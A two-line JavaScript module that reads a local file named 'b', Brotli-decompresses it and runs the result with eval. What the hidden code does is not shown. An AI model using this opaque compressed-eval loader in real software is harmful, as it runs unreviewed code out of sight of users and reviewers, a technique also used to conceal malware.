import f from"fs";import q from"zlib"
eval(q.brotliDecompressSync(f.readFileSync(import.meta.dirname+'/b'))+'')